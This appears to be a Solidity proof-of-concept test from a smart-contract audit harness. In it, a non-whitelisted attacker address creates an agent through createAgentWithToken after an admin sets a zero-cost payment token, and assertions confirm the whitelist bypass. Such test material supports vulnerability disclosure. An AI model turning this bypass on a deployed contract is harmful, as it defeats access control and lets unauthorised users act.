// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_201_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Admin configures a zero-cost payment token path.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        bytes32 pid = keccak256("whitelist-bypass-via-token");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";
        address privateWorker = address(0);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            proposal,
            privateWorker,
            serverURL,
            address(mockToken)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentViaToken", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "agent not created for attacker");
    }
}
